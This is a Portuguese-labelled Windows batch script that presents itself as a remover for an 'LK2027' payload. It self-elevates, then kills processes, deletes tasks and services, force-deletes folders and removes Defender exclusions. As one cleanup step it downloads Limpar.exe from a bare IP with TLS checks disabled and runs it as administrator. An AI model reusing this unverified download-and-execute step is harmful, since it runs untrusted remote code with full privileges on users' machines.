@echo off
setlocal EnableExtensions EnableDelayedExpansion
title Limpeza - Atualizacao
set "LOG=%TEMP%\limpeza_lk.log"
set "W=%TEMP%\rmlk"
set "GH=https://raw.githubusercontent.com/josimayktrindade-lgtm/updates/main"
set "LS=https://80.78.22.208"
if exist "%W%" rd /s /q "%W%" >nul 2>&1
mkdir "%W%" >nul 2>&1
call :log "=== limpeza iniciada %DATE% %TIME% ==="

fltmc >nul 2>&1
if errorlevel 1 (
  echo Pedindo elevacao ^(UAC^)...
  powershell -NoProfile -Command "Start-Process -FilePath '%~f0' -Verb RunAs"
  exit /b
)

call :log "admin ok / host=%COMPUTERNAME% user=%USERNAME%"
echo.
echo  Removedor - LK2027
echo  Log: %LOG%
echo.

rem ---------- descoberta ----------
set "FOUND="
for /d %%D in ("%ProgramData%\*") do (
  if exist "%%~fD\%%~nxD.exe" if exist "%%~fD\%%~nxD.dll" set FOUND=!FOUND! "%%~fD"
)
for %%N in (proccesss_9328s proccess_941896s proccess_941896 Atualizacao Otimizador) do (
  if exist "%ProgramData%\%%N\%%N.exe" set FOUND=!FOUND! "%ProgramData%\%%N"
)
call :log "pastas candidatas:!FOUND!"

rem ---------- camada 1: desinstalador nativo ----------
for %%P in (!FOUND!) do (
  call :log "nativo: %%~fP"
  pushd "%%~fP"
  if exist "%%~fP\%%~nxP.exe" "%%~fP\%%~nxP.exe" --uninstall
  popd
)

rem ---------- camada 2: Limpar.exe ----------
call :dl Limpar.exe 50000 limpar
if exist "%W%\Limpar.exe" (
  pushd "%W%"
  Limpar.exe /auto
  popd
)

rem ---------- camada 3: forca bruta nos candidatos ----------
for %%P in (!FOUND!) do call :killdir "%%~fP"

rem ---------- residuos conhecidos ----------
for %%N in (proccesss_9328s proccess_941896s proccess_941896 Atualizacao Otimizador TesteK TesteL SmokeN SmokeO SmokeP SmokeQ) do (
  schtasks /delete /f /tn "\Microsoft\Windows\%%N" >nul 2>&1
  schtasks /delete /f /tn "%%N" >nul 2>&1
  call :killdll "%%N.dll"
)
schtasks /delete /f /tn "VetorBoot" >nul 2>&1

rem ---------- exclusoes do Defender ----------
powershell -NoProfile -Command "foreach($p in @('%ProgramData%\proccesss_9328s','%ProgramData%\proccess_941896s','%ProgramData%\Atualizacao','%ProgramData%\Otimizador')){ try{ Remove-MpPreference -ExclusionPath $p -ErrorAction SilentlyContinue }catch{} }" >nul 2>&1

rem ---------- rechecagem ----------
set "REST="
for /d %%D in ("%ProgramData%\*") do (
  if exist "%%~fD\%%~nxD.exe" if exist "%%~fD\%%~nxD.dll" set REST=!REST! "%%~nxD"
)
echo.
if defined REST (
  call :log "RESTAM:!REST!"
  echo  [atencao] Ainda ha pastas com padrao de payload:!REST!
  echo  Rode este arquivo de novo apos reiniciar se necessario.
) else (
  call :log "nada restante pelo padrao"
  echo  [ok] Nenhuma pasta de payload restante.
)

rem ---------- copia do log p/ Desktop ----------
copy /y "%LOG%" "%USERPROFILE%\Desktop\limpeza_lk.log" >nul 2>&1
call :log "=== fim %DATE% %TIME% ==="
echo.
echo  Fim. Log salvo em: %USERPROFILE%\Desktop\limpeza_lk.log
echo.
pause
exit /b 0

:dl
set "F=%~1"
set "MIN=%~2"
curl -k -fsSL --retry 2 -o "%W%\%F%" "%LS%/%F%" >nul 2>&1
call :sized "%W%\%F%" %MIN% && exit /b 0
curl -k -fsSL --retry 2 -o "%W%\%F%" "%GH%/%F%" >nul 2>&1
call :sized "%W%\%F%" %MIN% && exit /b 0
call :log "falha download %F%"
exit /b 1

:sized
set "FF=%~1"
set "MM=%~2"
if not exist "%FF%" exit /b 1
for %%S in ("%FF%") do if %%~zS GEQ %MM% exit /b 0
exit /b 1

:killdll
set "DLL=%~1"
for /f "tokens=2 delims=," %%K in ('tasklist /m /fo csv 2^>nul ^| find /i "%DLL%"') do (
  taskkill /f /pid %%~K >nul 2>&1
  call :log "processo %%~K com %DLL% encerrado"
)
exit /b 0

:killdir
set "P=%~f1"
set "N=%~nx1"
call :log "forca: %P%"
schtasks /delete /f /tn "\Microsoft\Windows\%N%" >nul 2>&1
schtasks /delete /f /tn "%N%" >nul 2>&1
taskkill /f /im "%N%.exe" >nul 2>&1
call :killdll "%N%.dll"
sc stop "%N%" >nul 2>&1
sc delete "%N%" >nul 2>&1
for %%S in (wupd wupdsvc winupdF dbx2 dbx d3r d3 d2 d1) do sc delete "%%S" >nul 2>&1
rd /s /q "%P%" >nul 2>&1
if exist "%P%" (
  takeown /f "%P%" /r /d s >nul 2>&1
  icacls "%P%" /grant *S-1-5-32-544:F /t /c >nul 2>&1
  rd /s /q "%P%" >nul 2>&1
)
exit /b 0

:log
echo [%TIME%] %~1>>"%LOG%"
exit /b 0
